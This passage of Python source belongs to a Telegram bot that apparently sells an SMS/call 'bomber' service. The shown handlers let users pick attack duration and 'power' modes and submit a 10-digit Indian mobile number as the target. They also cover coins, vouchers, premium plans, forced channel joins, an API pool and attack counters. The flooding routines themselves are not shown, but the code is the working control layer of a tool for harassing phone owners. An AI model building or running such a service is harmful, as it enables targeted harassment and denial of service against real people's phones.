                "used_up": "❌ Voucher used up.", "already_redeemed": "❌ Already redeemed."}
        await update.message.reply_text(msgs.get(result["error"], "❌ Invalid voucher."))
        return
    new_bal = bomber.db.get_coins(update.effective_user.id)
    await update.message.reply_text(
        f"✅ <b>Voucher Redeemed!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🎟 Code: <code>{code}</code>\n"
        f"🪙 Added: <b>+{result['coins']} coins</b>\n"
        f"💰 New Balance: <b>{new_bal} coins</b>",
        parse_mode="HTML",
    )


async def wallet_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await show_wallet_menu(update, context)


async def ping_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """BOT LATENCY ping — measures round-trip time to Telegram, NOT APIs."""
    if not await ensure_user_allowed(update, context):
        return
    if update.callback_query:
        msg = update.callback_query.message
    else:
        msg = await update.message.reply_text("🏓 Pinging bot…")

    t0 = time.time()
    try:
        await context.bot.get_me()
        api_ping = int((time.time() - t0) * 1000)
    except Exception as e:
        await msg.edit_text(f"❌ Bot ping failed: {e}")
        return

    t1 = time.time()
    try:
        await msg.edit_text("🏓 …")
        edit_ping = int((time.time() - t1) * 1000)
    except Exception:
        edit_ping = -1

    total = api_ping + (edit_ping if edit_ping >= 0 else 0)
    text = (
        "🏓 <b>BOT LATENCY</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"⚡ Telegram API: <b>{api_ping} ms</b>\n"
        f"✏️ Message edit: <b>{edit_ping if edit_ping >= 0 else 'N/A'} ms</b>\n"
        f"📊 Total: <b>{total} ms</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "<i>This measures the bot's connection to Telegram, not target APIs.</i>"
    )
    await msg.edit_text(text, parse_mode="HTML")


# ==========================================
# 🛡️ ADMIN PANEL
# ==========================================
def admin_panel_markup() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("📊 Stats", callback_data="adm_stats"),
            InlineKeyboardButton("🔥 Active Attacks", callback_data="adm_attacks"),
        ],
        [
            InlineKeyboardButton("💎 Premium Users", callback_data="adm_premium_list"),
            InlineKeyboardButton("🚫 Banned Users", callback_data="adm_banned_list"),
        ],
        [
            InlineKeyboardButton("🛡 Protected Numbers", callback_data="adm_protect_menu"),
            InlineKeyboardButton("📢 Force Channels", callback_data="adm_channels_menu"),
        ],
        [
            InlineKeyboardButton("🎟 Vouchers", callback_data="adm_vouchers"),
            InlineKeyboardButton("🪙 Give Coins", callback_data="adm_give_coins"),
        ],
        [
            InlineKeyboardButton("🔌 API Manager", callback_data="adm_api_mgr"),
            InlineKeyboardButton("💰 Price Settings", callback_data="adm_prices"),
        ],
        [
            InlineKeyboardButton("🔧 Maintenance", callback_data="adm_maint"),
            InlineKeyboardButton("📣 Broadcast", callback_data="adm_broadcast"),
        ],
        [
            InlineKeyboardButton("📄 Download DB", callback_data="adm_download_db"),
            InlineKeyboardButton("☁️ Backup Now", callback_data="adm_backup_now"),
        ],
        [InlineKeyboardButton("🗄 DB Sync Info", callback_data="adm_dbinfo")],
        [InlineKeyboardButton("⬅️ Main Menu", callback_data="menu_home")],
    ])


async def open_admin_panel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not bomber.is_admin(user_id):
        return
    stats = bomber.db.get_stats()
    try:
        sync_status = "✅ Active" if hosting.is_active() else "⚠️ Off"
    except Exception:
        sync_status = "⚠️ Unknown"
    maint = "🔴 ON" if maintenance_on() else "🟢 OFF"
    pushes = 0
    try:
        pushes = hosting._state["pushes"]
    except Exception:
        pass
    text = (
        "🛠 <b>ADMIN CONTROL PANEL</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"👥 Users: <b>{stats['total_users']}</b>  |  💎 VIP: <b>{stats['active_premium']}</b>\n"
        f"🚫 Banned: <b>{stats['banned_users']}</b>  |  🛡 Protected: <b>{stats['protected_count']}</b>\n"
        f"📢 Channels: <b>{stats['channels_count']}</b>  |  🎯 Attacks: <b>{stats['total_attacks']}</b>\n"
        f"🪙 Total Coins: <b>{stats['total_coins']}</b>  |  🎟 Vouchers: <b>{stats['voucher_count']}</b>\n"
        f"🔌 APIs: <b>{stats['api_count']}</b>  |  🔥 Active Now: <b>{len(bomber.active_attacks)}</b>\n"
        f"🔧 Maintenance: <b>{maint}</b>\n"
        f"☁️ GitHub DB Sync: <b>{sync_status}</b> (Pushes: <b>{pushes}</b>)\n"
        "━━━━━━━━━━━━━━━━━━━━"
    )
    markup = admin_panel_markup()
    if update.callback_query:
        await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def backup_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    status_msg = await update.message.reply_text("⏳ Taking SQLite snapshot and pushing to GitHub…")
    ok, details = hosting.backup_now("chore(db): manual /backup by admin", force=True)
    api_ok = await _sync_api_file_to_github()
    prefix = "✅" if ok else "❌"
    api_line = "✅ API JSON synced" if api_ok else "⚠️ API JSON not synced"
    await status_msg.edit_text(
        f"{prefix} <b>GitHub Backup</b>\n{details}\n{api_line}", parse_mode="HTML")


async def dbinfo_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    await _send_dbinfo(update.message.reply_text)


async def _send_dbinfo(send_fn):
    local_kb = round(os.path.getsize(DB_NAME) / 1024, 2) if os.path.exists(DB_NAME) else 0
    api_kb = round(os.path.getsize(API_DATA_FILE) / 1024, 2) if os.path.exists(API_DATA_FILE) else 0
    last_ok = hosting._state["last_ok"].strftime("%Y-%m-%d %H:%M:%S UTC") if hosting._state["last_ok"] else "never"
    text = (
        "🗄 <b>DATABASE & GITHUB SYNC</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"• <b>Sync Enabled:</b> {'✅ Yes' if hosting.is_active() else '❌ No'}\n"
        f"• <b>Repo:</b> <code>{hosting.GH_REPO or 'none'}</code> ({hosting.GH_BRANCH})\n"
        f"• <b>Main DB Path:</b> <code>{hosting._resolve_gh_path()}</code>\n"
        f"• <b>API DB Path:</b> <code>{_get_api_gh_path()}</code>\n"
        f"• <b>Local Main DB:</b> <code>{DB_NAME}</code> ({local_kb} KB)\n"
        f"• <b>Local API DB:</b> <code>{API_DATA_FILE}</code> ({api_kb} KB)\n"
        f"• <b>Pending:</b> {'🟡 Yes' if hosting._dirty.is_set() else '🟢 Clean'}\n"
        f"• <b>Debounce:</b> {hosting.BACKUP_INTERVAL}s\n"
        f"• <b>Total Backups:</b> {hosting._state['pushes']}\n"
        f"• <b>Last Backup:</b> {last_ok}\n"
        f"• <b>Last SHA:</b> <code>{hosting._state['sha'] or 'none'}</code>\n"
        f"• <b>Last Status:</b> {hosting._state['last_msg']}\n"
        "━━━━━━━━━━━━━━━━━━━━"
    )
    await send_fn(text, parse_mode="HTML")


async def protect_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text("Usage: <code>/protect 9876543210 [reason]</code>", parse_mode="HTML")
        return
    phone = context.args[0].strip()
    if not phone.isdigit() or len(phone) != 10:
        await update.message.reply_text("❌ Enter a valid 10-digit number.")
        return
    reason = " ".join(context.args[1:]).strip() or "Protected by Admin"
    bomber.db.protect_number(phone, update.effective_user.id, reason)
    await update.message.reply_text(f"🛡️ Number <code>+91 {phone}</code> is now <b>PROTECTED</b>.", parse_mode="HTML")


async def unprotect_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text("Usage: <code>/unprotect 9876543210</code>", parse_mode="HTML")
        return
    phone = context.args[0].strip()
    removed = bomber.db.unprotect_number(phone, update.effective_user.id)
    if removed:
        await update.message.reply_text(f"🔓 Number <code>+91 {phone}</code> unprotected.", parse_mode="HTML")
    else:
        await update.message.reply_text("ℹ️ That number was not protected.")


async def protected_list_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    rows = bomber.db.get_protected_numbers()
    if not rows:
        await update.message.reply_text("🛡 No numbers are currently protected.")
        return
    lines = ["🛡 <b>PROTECTED NUMBERS</b>", "━━━━━━━━━━━━━━━━━━━━"]
    for r in rows[:30]:
        lines.append(f"• <code>+91 {r['phone']}</code> — {r['reason'] or 'Protected'}")
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def grant_vip_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if len(context.args) < 2 or not context.args[0].isdigit() or not context.args[1].isdigit():
        await update.message.reply_text("Usage: <code>/grant &lt;user_id&gt; &lt;days&gt;</code>", parse_mode="HTML")
        return
    target_id = int(context.args[0])
    days = int(context.args[1])
    exp = bomber.db.set_premium_days(target_id, days, extend=True)
    await update.message.reply_text(
        f"💎 Granted <b>{days} days</b> Premium to <code>{target_id}</code>.\n"
        f"Expires: <b>{exp.strftime('%Y-%m-%d %H:%M')}</b>", parse_mode="HTML")


async def revoke_vip_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args or not context.args[0].isdigit():
        await update.message.reply_text("Usage: <code>/revoke &lt;user_id&gt;</code>", parse_mode="HTML")
        return
    target_id = int(context.args[0])
    bomber.db.revoke_premium(target_id)
    await update.message.reply_text(f"🗑 Revoked Premium from <code>{target_id}</code>.", parse_mode="HTML")


async def ban_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args or not context.args[0].isdigit():
        await update.message.reply_text("Usage: <code>/ban &lt;user_id&gt;</code>", parse_mode="HTML")
        return
    target_id = int(context.args[0])
    if target_id == ADMIN_ID:
        await update.message.reply_text("❌ Cannot ban the primary admin.")
        return
    bomber.db.set_ban_status(target_id, True)
    await update.message.reply_text(f"🔨 Banned user <code>{target_id}</code>.", parse_mode="HTML")


async def unban_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args or not context.args[0].isdigit():
        await update.message.reply_text("Usage: <code>/unban &lt;user_id&gt;</code>", parse_mode="HTML")
        return
    target_id = int(context.args[0])
    bomber.db.set_ban_status(target_id, False)
    await update.message.reply_text(f"✅ Unbanned user <code>{target_id}</code>.", parse_mode="HTML")


async def add_channel_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text(
            "Usage: <code>/addchannel &lt;chat_id|@username&gt; [invite_link]</code>\n"
            "Example: <code>/addchannel -1001234567890 https://t.me/+abc</code>\n"
            "Or: <code>/addchannel @mychannel</code>",
            parse_mode="HTML",
        )
        return
    chat_id = context.args[0].strip()
    invite_link = context.args[1].strip() if len(context.args) > 1 else ""
    await _do_add_channel(update.message, context, chat_id, invite_link)


async def _do_add_channel(reply_fn, context, chat_id, invite_link=""):
    """Shared logic for adding a force-join channel."""
    title = chat_id
    lookup = int(chat_id) if chat_id.lstrip("-").isdigit() else chat_id
    try:
        chat_obj = await context.bot.get_chat(lookup)
        title = chat_obj.title or chat_id
        if not invite_link and getattr(chat_obj, "username", None):
            invite_link = f"https://t.me/{chat_obj.username}"
    except Exception as e:
        await reply_fn(
            f"⚠️ Could not access chat <code>{chat_id}</code>\n"
            f"Error: <code>{str(e)[:120]}</code>\n\n"
            "Make sure the bot is a member/admin of the channel/group.",
            parse_mode="HTML")
        return

    # Auto-create invite link if still missing
    if not invite_link:
        try:
            link_obj = await context.bot.create_chat_invite_link(
                chat_id=lookup,
                name="Stallion Force Join",
                member_limit=0,
            )
            invite_link = link_obj.invite_link
        except Exception as e:
            await reply_fn(
                f"⚠️ Could not auto-create invite link for <code>{chat_id}</code>.\n"
                f"Error: <code>{str(e)[:120]}</code>\n\n"
                "Please provide one manually:\n"
                f"<code>/addchannel {chat_id} https://t.me/+xxxxx</code>",
                parse_mode="HTML")
            return

    bomber.db.add_force_channel(chat_id, title=title, invite_link=invite_link)

    # Warn if bot can't verify membership (e.g. not admin in channel)
    warn = ""
    try:
        await context.bot.get_chat_member(chat_id=lookup, user_id=ADMIN_ID)
    except Exception as e:
        warn = (
            "\n\n⚠️ <b>Warning:</b> Bot cannot verify membership in this chat "
            f"({str(e)[:80]}).\n"
            "Force-join will be <b>skipped</b> for users until you promote the bot to admin."
        )

    await reply_fn(
        f"📢 <b>Force-join added</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"📝 Title: <b>{title}</b>\n"
        f"🆔 Chat ID: <code>{chat_id}</code>\n"
        f"🔗 Link: {invite_link}{warn}",
        parse_mode="HTML")


async def remove_channel_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text("Usage: <code>/remchannel &lt;chat_id|@username&gt;</code>", parse_mode="HTML")
        return
    chat_id = context.args[0].strip()
    removed = bomber.db.remove_force_channel(chat_id)
    if removed:
        await update.message.reply_text(f"🗑 Removed <code>{chat_id}</code>.", parse_mode="HTML")
    else:
        await update.message.reply_text("ℹ️ Not found.")


async def logs_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    rows = bomber.db.get_recent_logs(20)
    if not rows:
        await update.message.reply_text("📜 No logs yet.")
        return
    lines = ["📜 <b>RECENT LOGS</b>", "━━━━━━━━━━━━━━━━━━━━"]
    for r in rows:
        ts = str(r["created_at"])[11:19] if r["created_at"] else ""
        uid = r["user_id"] or "-"
        lines.append(f"<code>[{ts}]</code> <b>{r['action']}</b> | uid:<code>{uid}</code> | {r['details'] or ''}")
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def gen_voucher_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if len(context.args) < 2 or not context.args[0].isdigit() or not context.args[1].isdigit():
        await update.message.reply_text(
            "Usage: <code>/genvoucher &lt;coins&gt; &lt;uses&gt; [days]</code>", parse_mode="HTML")
        return
    coins = int(context.args[0])
    uses = int(context.args[1])
    days = int(context.args[2]) if len(context.args) > 2 and context.args[2].isdigit() else None
    if coins < 1 or uses < 1:
        await update.message.reply_text("❌ Must be positive.")
        return
    if days is not None and days < 1:
        await update.message.reply_text("❌ Days must be positive.")
        return
    expiry = (datetime.now() + timedelta(days=days)).isoformat() if days else None
    code = bomber.db.create_voucher(coins, uses, expiry, update.effective_user.id)
    if not code:
        await update.message.reply_text("❌ Failed to generate code.")
        return
    exp_str = f"{days} days" if days else "Never"
    await update.message.reply_text(
        f"✅ <b>Voucher Created!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🎟 <b>Code:</b> <code>{code}</code>\n"
        f"🪙 <b>Coins:</b> {coins}\n"
        f"🎯 <b>Uses:</b> {uses}\n"
        f"📅 <b>Expires:</b> {exp_str}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Redeem: <code>/redeem {code}</code>", parse_mode="HTML")


async def del_voucher_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text("Usage: <code>/delvoucher &lt;code&gt;</code>", parse_mode="HTML")
        return
    code = context.args[0].strip().upper()
    if bomber.db.delete_voucher(code):
        await update.message.reply_text(f"🗑 Deleted <code>{code}</code>.", parse_mode="HTML")
    else:
        await update.message.reply_text(f"ℹ️ Not found: <code>{code}</code>.", parse_mode="HTML")


async def give_coins_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if len(context.args) < 2 or not context.args[0].isdigit() or not context.args[1].isdigit():
        await update.message.reply_text(
            "Usage: <code>/givecoins &lt;user_id&gt; &lt;amount&gt;</code>", parse_mode="HTML")
        return
    tid = int(context.args[0])
    amount = int(context.args[1])
    if amount < 1:
        await update.message.reply_text("❌ Amount must be positive.")
        return
    new_bal = bomber.db.add_coins(tid, amount, "coin_add")
    await update.message.reply_text(
        f"🪙 Gave <b>{amount} coins</b> to <code>{tid}</code>.\nNew balance: <b>{new_bal}</b>",
        parse_mode="HTML")


async def maint_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args:
        cur = "ON" if maintenance_on() else "OFF"
        await update.message.reply_text(
            f"🔧 Maintenance is currently <b>{cur}</b>.\n"
            "Use: <code>/maint on</code> or <code>/maint off</code>", parse_mode="HTML")
        return
    action = context.args[0].lower()
    if action == "on":
        bomber.db.set_setting("maintenance_mode", "on")
        await update.message.reply_text("🔧 <b>Maintenance ON</b> — non-admins are blocked.", parse_mode="HTML")
    elif action == "off":
        bomber.db.set_setting("maintenance_mode", "off")
        await update.message.reply_text("🟢 <b>Maintenance OFF</b> — broadcasting to users…", parse_mode="HTML")
        asyncio.create_task(_broadcast_back_online(context))
    else:
        await update.message.reply_text("❌ Use <code>/maint on</code> or <code>/maint off</code>.", parse_mode="HTML")


async def _broadcast_back_online(context):
    user_ids = bomber.db.get_all_user_ids()
    sent, failed = 0, 0
    for uid in user_ids:
        try:
            await context.bot.send_message(
                chat_id=uid,
                text=(
                    "🟢 <b>Bot is back online!</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━\n"
                    "All features are operational again.\n"
                    f"📩 {ADMIN_CONTACT}"
                ),
                parse_mode="HTML",
            )
            sent += 1
            await asyncio.sleep(0.05)
        except Exception:
            failed += 1
    bomber.db.log_activity(ADMIN_ID, "MAINT_OFF_BROADCAST", f"sent={sent} failed={failed}")


async def _send_main_db_txt(chat_id: int, context):
    txt = bomber.db.dump_db_as_text()
    buf = BytesIO(txt.encode("utf-8"))
    await context.bot.send_document(
        chat_id=chat_id,
        document=InputFile(buf, filename=f"stallion_main_db_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"),
        caption="📊 Main database snapshot (users, settings, coins, vouchers, channels, logs)",
    )


async def _send_api_db_txt(chat_id: int, context):
    txt = api_db.dump_as_text()
    buf = BytesIO(txt.encode("utf-8"))
    await context.bot.send_document(
        chat_id=chat_id,
        document=InputFile(buf, filename=f"stallion_api_db_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"),
        caption="🔌 API database snapshot (from apis_data.json)",
    )


async def download_db_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    rows = [
        [InlineKeyboardButton("📊 Main DB (users, settings, etc.)", callback_data="adm_dl_main_db")],
        [InlineKeyboardButton("🔌 API DB (apis_data.json)", callback_data="adm_dl_api_db")],
    ]
    await update.message.reply_text(
        "📄 <b>SELECT DATABASE TO DOWNLOAD</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "• <b>Main DB</b>: users, premium, settings, coins, vouchers, channels, logs\n"
        "• <b>API DB</b>: API pool configuration (apis_data.json)\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Both are delivered as a well-formatted <b>.txt</b> file.",
        reply_markup=InlineKeyboardMarkup(rows),
        parse_mode="HTML",
    )


async def setprice_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args:
        p = configured_prices()
        await update.message.reply_text(
            "💰 <b>Current prices</b>\n"
            f"• 10 days: {p['10']}\n• 30 days: {p['30']}\n• 365 days: {p['365']}\n"
            f"• Bot src: {p['bot_src']}\n\n"
            "Update: <code>/setprice 10=₹60,30=₹180</code>",
            parse_mode="HTML")
        return
    raw = " ".join(context.args)
    updated = 0
    valid_keys = {"10", "30", "365", "bot_src"}
    for item in raw.split(","):
        item = item.strip()
        if "=" not in item:
            continue
        k, v = item.split("=", 1)
        k, v = k.strip(), v.strip()
        if k in valid_keys and v:
            bomber.db.set_setting(f"price_{k}", v)
            updated += 1
    await update.message.reply_text(f"✅ Updated <b>{updated}</b> price(s).", parse_mode="HTML")


async def setpowers_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if len(context.args) < 2 or not context.args[0].isdigit():
        await update.message.reply_text(
            "Usage: <code>/setpowers &lt;user_id&gt; &lt;100,200,300&gt;</code>\n"
            "Example: <code>/setpowers 123456789 100,200</code>", parse_mode="HTML")
        return
    uid = int(context.args[0])
    powers = [p.strip() for p in context.args[1].split(",") if p.strip() in POWER_MODES]
    if not powers:
        await update.message.reply_text("❌ No valid power modes. Use: 100,200,300")
        return
    bomber.db.set_user_powers(uid, powers)
    await update.message.reply_text(
        f"⚡ Updated power permissions for <code>{uid}</code>: <b>{', '.join(powers)}%</b>",
        parse_mode="HTML")


# ==========================================
# 🔘 CALLBACK ROUTER
# ==========================================
# All callback prefixes that belong to the admin panel.
ADMIN_CALLBACK_PREFIXES = ("adm_", "api_", "maint_", "price_edit_")


async def handle_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not query or not query.data:
        return
    data = query.data
    user_id = query.from_user.id
    await query.answer()

    if data == "verify_join":
        joined, missing = await check_force_join(context.bot, user_id)
        if joined:
            await query.edit_message_text("✅ Verification successful!")
            await start(update, context)
        else:
            await query.edit_message_text(
                "❌ Still missing required channels. Join them and tap Verify:",
                reply_markup=build_force_join_markup(missing))
        return

    if not await ensure_user_allowed(update, context):
        return

    # ===== ADMIN CALLBACKS =====
    if data == "admin_panel" and bomber.is_admin(user_id):
        bomber.user_states.pop(user_id, None)
        await open_admin_panel(update, context)
        return

    if data.startswith(ADMIN_CALLBACK_PREFIXES) and bomber.is_admin(user_id):
        await _handle_admin_callback(query, context, data, user_id)
        return

    # ===== USER MENU =====
    if data == "menu_home":
        bomber.user_states.pop(user_id, None)
        await start(update, context)
    elif data == "menu_attack":
        bomber.user_states.pop(user_id, None)
        await show_attack_menu(update, context)
    elif data == "menu_premium":
        await show_premium_menu(update, context)
    elif data == "menu_account":
        await show_account_info(update, context)
    elif data == "menu_referral":
        await show_referral_info(update, context)
    elif data == "menu_wallet":
        bomber.user_states.pop(user_id, None)
        await show_wallet_menu(update, context)
    elif data == "menu_buy_src":
        await show_buy_src(update, context)

    # ===== WALLET =====
    elif data == "wallet_daily_gift":
        if not bomber.db.can_claim_daily_gift(user_id):
            await query.edit_message_text(
                "🎁 <b>Already Claimed Today</b>\n\nCome back tomorrow!",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Back", callback_data="menu_wallet")]]),
                parse_mode="HTML")
            return
        new_bal = bomber.db.claim_daily_gift(user_id, DAILY_GIFT_COINS)
        await query.edit_message_text(
            f"🎁 <b>Daily Gift Claimed!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🪙 Added: <b>+{DAILY_GIFT_COINS} coins</b>\n"
            f"💰 New Balance: <b>{new_bal} coins</b>",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Back", callback_data="menu_wallet")]]),
            parse_mode="HTML")
    elif data == "wallet_redeem_voucher":
        bomber.user_states[user_id] = {"step": "awaiting_voucher_code"}
        await query.edit_message_text(
            "🎟 <b>REDEEM VOUCHER</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "Send your voucher code below.",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Cancel", callback_data="menu_wallet")]]),
            parse_mode="HTML")

    # ===== PACKAGES =====
    elif data.startswith("pkg_"):
        pkg_key = data.split("_", 1)[1]
        pkg = PREMIUM_PACKAGES.get(pkg_key)
        prices = configured_prices()
        if pkg:
            await query.edit_message_text(
                f"💎 <b>{pkg['name']}</b>\n"
                f"• Duration: <b>{pkg['days']} days</b>\n"
                f"• Price: <b>{prices.get(pkg_key, pkg['price'])}</b>\n\n"
                f"Send your User ID (<code>{user_id}</code>) to {ADMIN_CONTACT} to activate.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Back", callback_data="menu_premium")]]),
                parse_mode="HTML")

    # ===== DURATION =====
    elif data.startswith("dur_"):
        choice = data.split("_", 1)[1]
        if choice == "custom":
            if not bomber.is_premium(user_id):
                await query.edit_message_text(
                    "🔒 Custom timer is Premium-only.",
                    reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("💎 View Plans", callback_data="menu_premium")]]),
                    parse_mode="HTML")
                return
            max_dur = bomber.get_max_duration(user_id)
            bomber.user_states[user_id] = {"step": "awaiting_custom_duration", "max": max_dur}
            await query.edit_message_text(
                f"⏱ <b>Custom Timer</b>\nEnter duration in minutes (1 to {max_dur}):",
                parse_mode="HTML")
        else:
            duration = int(choice)
            if not bomber.is_premium(user_id):
                duration = min(duration, NORMAL_DURATION)
                bomber.user_states[user_id] = {"step": "awaiting_phone", "duration": duration, "power": "100"}
                cost = duration * COIN_COST_PER_MINUTE
                await query.edit_message_text(
                    f"🎯 <b>Send Target Number</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"⏱ Duration: <b>{duration} min</b>\n"
                    f"💵 Cost: <b>{cost} coins</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"Send the <b>10-digit</b> Indian mobile number:",
                    parse_mode="HTML")
            else:
                # Validate against max for this user
                max_dur = bomber.get_max_duration(user_id)
                if duration > max_dur:
                    await query.answer(f"Max is {max_dur} minutes for you.", show_alert=True)
                    return
                bomber.user_states[user_id] = {"step": "awaiting_power", "duration": duration}
                await show_power_menu(update, context, duration)

    # ===== POWER =====
    elif data.startswith("power_"):
        power_key = data.split("_", 1)[1]
        state = bomber.user_states.get(user_id, {})
        duration = state.get("duration", NORMAL_DURATION)
        if power_key not in POWER_MODES:
            return
        allowed = bomber.get_user_power_options(user_id)
        if power_key not in allowed:
            await query.edit_message_text(
                "🔒 That power mode is not available for your account.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Back", callback_data="menu_attack")]]),
                parse_mode="HTML")
            return
        cfg = POWER_MODES[power_key]
        bomber.user_states[user_id] = {"step": "awaiting_phone", "duration": duration, "power": power_key}
        dur_label = f"{duration} min" if duration < 60 else f"{duration // 60}h {duration % 60}m"
        await query.edit_message_text(
            f"🎯 <b>Send Target Number</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"⏱ Duration: <b>{dur_label}</b>\n"
            f"⚡ Power: <b>{cfg['label']}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"Send the <b>10-digit</b> Indian mobile number:",
            parse_mode="HTML")


# ==========================================
# 🛠 ADMIN CALLBACK HANDLER
# ==========================================
async def _handle_admin_callback(query, context, data, user_id):
    back = InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]])

    if data == "adm_stats":
        stats = bomber.db.get_stats()
        logs = bomber.db.get_recent_logs(10)
        log_lines = [f"• <code>{r['action']}</code> ({r['user_id']}) {r['details'] or ''}" for r in logs]
        text = (
            "📊 <b>SYSTEM STATS</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"Users: <b>{stats['total_users']}</b>\n"
            f"Premium: <b>{stats['active_premium']}</b>\n"
            f"Banned: <b>{stats['banned_users']}</b>\n"
            f"Protected: <b>{stats['protected_count']}</b>\n"
            f"Attacks: <b>{stats['total_attacks']}</b>\n"
            f"Coins: <b>{stats['total_coins']}</b>\n"
            f"Vouchers: <b>{stats['voucher_count']}</b>\n"
            f"APIs: <b>{stats['api_count']}</b>\n"
            f"Active Now: <b>{len(bomber.active_attacks)}</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            + ("\n".join(log_lines) if log_lines else "No recent logs.")
        )
        await query.edit_message_text(text, reply_markup=back, parse_mode="HTML")

    elif data == "adm_attacks":
        await _show_active_attacks(query)

    elif data == "adm_premium_list":
        await _show_premium_list(query)

    elif data == "adm_banned_list":
        await _show_banned_list(query)

    elif data == "adm_protect_menu":
        protected = bomber.db.get_protected_numbers()
        listing = ", ".join(f"<code>{r['phone']}</code>" for r in protected[:15]) or "None"
        bomber.user_states[user_id] = {"step": "admin_toggle_protect"}
        await query.edit_message_text(
            f"🛡 <b>NUMBER PROTECTION</b>\nProtected: {listing}\n\nSend a 10-digit number to toggle:",
            reply_markup=back, parse_mode="HTML")

    elif data == "adm_channels_menu":
        chs = bomber.db.get_force_channels()
        if chs:
            lines = []
            for c in chs:
                link = c["invite_link"] or "(no link)"
                lines.append(f"• <b>{c['title']}</b> (<code>{c['chat_id']}</code>)\n  🔗 {link}")
        else:
            lines = ["None configured."]
        bomber.user_states[user_id] = {"step": "admin_channel_action"}
        await query.edit_message_text(
            "📢 <b>FORCE CHANNELS</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            + "\n".join(lines)
            + "\n━━━━━━━━━━━━━━━━━━━━\n\n"
            "Send: <code>add &lt;chat_id|@username&gt; [invite_link]</code>\n"
            "or <code>remove &lt;chat_id|@username&gt;</code>\n"
            "<i>Bot must be admin in the chat to auto-create invite links and verify membership.</i>",
            reply_markup=back, parse_mode="HTML")

    elif data == "adm_broadcast":
        bomber.user_states[user_id] = {"step": "admin_broadcast_text"}
        await query.edit_message_text(
            "📣 <b>BROADCAST</b>\nSend the message text:", reply_markup=back, parse_mode="HTML")

    elif data == "adm_vouchers":
        vouchers = bomber.db.list_vouchers()
        active = sum(1 for v in vouchers if int(v["uses_left"] or 0) > 0)
        text = (
